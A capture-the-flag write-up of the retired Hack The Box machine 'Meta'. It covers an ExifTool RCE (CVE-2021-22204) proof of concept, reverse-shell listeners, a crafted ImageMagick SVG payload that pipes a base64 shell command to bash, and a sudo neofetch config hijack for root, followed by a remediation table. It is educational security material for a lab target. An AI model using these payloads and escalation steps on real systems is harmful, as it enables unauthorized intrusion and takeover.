# HackTheBox — Meta

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux (Debian)
**Target IP:** 10.10.11.140 *(HTB-assigned, changes per instance)*
**Hostnames:** `artcorp.htb`, `dev01.artcorp.htb`
**Skills:** Subdomain enumeration, ExifTool RCE (CVE-2021-22204), ImageMagick command injection, process monitoring, sudo misconfiguration abuse

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values have been redacted below — only the method is shown.

## Summary

Meta is a medium-rated Linux machine centered on an image metadata viewer. The application runs ExifTool on user-uploaded images and is vulnerable to a known remote code execution CVE, giving an initial foothold as `www-data`. Monitoring background processes reveals a cron job that converts uploaded images using a vulnerable version of ImageMagick's `mogrify`, which is exploitable via a crafted SVG to execute commands as the user `thomas`. Root is obtained by abusing a sudo rule that allows running `neofetch`, whose configuration file can be hijacked due to a misconfigured `XDG_CONFIG_HOME` environment variable.

## Enumeration

### Nmap

```
22/tcp open  ssh
80/tcp open  http
```

Visiting the web server on port 80 redirected to the hostname `artcorp.htb`, which was added to `/etc/hosts`. The root site showed a default/static page with nothing of immediate interest.

### Directory & Subdomain Enumeration

Directory brute-forcing with `wfuzz` against `artcorp.htb` turned up nothing of significant interest. Subdomain enumeration with `wfuzz`, however, revealed a virtual host:

```
dev01.artcorp.htb
```

This was also added to `/etc/hosts`.

### Application Discovery

Visiting `dev01.artcorp.htb` showed a development page linking to an image metadata-viewing tool called **MetaView**. Uploading a test image returned a dump of the file's metadata — output that closely resembled that of the command-line tool **ExifTool**.

## Initial Access

### CVE-2021-22204 — ExifTool RCE

The metadata output format strongly suggested the backend was calling ExifTool directly on uploaded files. A known vulnerability, **CVE-2021-22204**, allows remote code execution in vulnerable ExifTool versions through a crafted DjVu file disguised as an image, leveraging ExifTool's handling of embedded Ghostscript/DjVu metadata.

A public proof-of-concept was used:

```bash
git clone https://github.com/convisolabs/CVE-2021-22204-exiftool
```

Dependencies were installed to build the malicious file:

```bash
sudo apt install djvulibre-bin exiftool
```

A listener was started to catch the resulting reverse shell:

```bash
nc -nvlp 9001
```

The exploit script was then run to generate the malicious image:

```bash
python3 exploit.py
```

Uploading the generated image to MetaView and letting the application process it triggered the payload, resulting in a reverse shell as **`www-data`**.

## Lateral Movement — Shell as `thomas`

### Process Monitoring

With a foothold as `www-data`, `pspy64` was uploaded and run to observe background processes without root privileges. This revealed a script, `convert_image.sh` (located in `/usr/local/bin`), being executed roughly once per minute under the user `thomas`.

Inspecting the script showed it used ImageMagick's `mogrify` to convert uploaded files to PNG:

```bash
cd /var/www/dev01.artcorp.htb/convert_images/ && /usr/local/bin/mogrify -format png *.* 2>/dev/null
pkill mogrify
```

### ImageMagick Command Injection

Checking the installed ImageMagick/`mogrify` version showed it was vulnerable to a known command injection flaw in how ImageMagick parses certain SVG/MVG constructs — the `authenticate` attribute can be abused to break out of its expected context and inject shell commands.

A malicious `poc.svg` file was crafted:

```xml
<image authenticate='ff" `echo "<base64-encoded reverse shell command>" | base64 -d | bash`;"'>
  <read filename="pdf:/etc/passwd"/>
  <get width="base-width" height="base-height" />
  <resize geometry="400x400" />
  <write filename="test.png" />
  <svg width="700" height="700" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
    <image xlink:href="msl:mog-shell.svg" height="100" width="100"/>
  </svg>
</image>
```

This file was dropped into the directory being monitored by the cron job. A second listener was started:

```bash
nc -nvlp 1337
```

Once the `convert_image.sh` cron job processed the malicious file (running as `thomas`), the embedded command executed, catching a reverse shell as **`thomas`**.

For a more stable session, `thomas`'s SSH key was copied from the box and used to SSH in directly. `user.txt` was retrieved from `thomas`'s home directory.

## Privilege Escalation

Running `sudo -l` as `thomas` showed permission to run `/usr/bin/neofetch` as root, with no arguments permitted — and critically, with the `$XDG_CONFIG_HOME` environment variable preserved by the sudo rule.

[GTFOBins](https://gtfobins.github.io/gtfobins/neofetch/) documents that `neofetch` reads a user-controllable configuration file and will execute arbitrary shell commands placed in it. Since `$XDG_CONFIG_HOME` was preserved by sudo and initially unset/empty, it could be pointed at a location the user controls:

```bash
export XDG_CONFIG_HOME="$HOME/.config"
echo "exec /bin/bash" >> /home/thomas/.config/neofetch/config.conf
sudo /usr/bin/neofetch ""
```

Running `neofetch` as root then executed the injected command from the config file, dropping a **root** shell. `root.txt` was retrieved to confirm full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2021-22204 (ExifTool RCE) | Outdated ExifTool version processing untrusted, user-uploaded files | Keep ExifTool and all file-parsing libraries patched; sandbox/isolate any process that parses untrusted file uploads |
| ImageMagick command injection | Outdated `mogrify`/ImageMagick parsing untrusted SVG/image input with an exploitable `authenticate` attribute handling flaw | Patch ImageMagick to a fixed version; apply a restrictive `policy.xml` disabling risky coders (e.g. MSL, URL, EPHEMERAL, HTTPS) for untrusted input |
| Automated processing of untrusted uploads | A privileged cron job (running as `thomas`) blindly converts anything placed in an upload directory | Run file-conversion jobs in a sandboxed/unprivileged container; never process untrusted uploads as a different, more privileged user |
| Sudo + preserved `XDG_CONFIG_HOME` | A seemingly harmless sudo rule for `neofetch` combined with an attacker-controllable environment variable and config-file code execution | Avoid granting sudo on binaries with known GTFOBins entries; explicitly reset or strip environment variables via sudo's `env_reset`/`!setenv` directives; apply least privilege for sudo rules |

## Tools Used

- `nmap` — port/service scanning
- `wfuzz` — directory and subdomain brute-forcing
- CVE-2021-22204 PoC (ExifTool) — initial RCE
- `pspy64` — unprivileged process monitoring
- ImageMagick/`mogrify` SVG injection PoC — lateral movement
- `netcat` — reverse shell listeners
- `ssh` — stable access using recovered key
- GTFOBins (`neofetch` entry) — privilege escalation reference
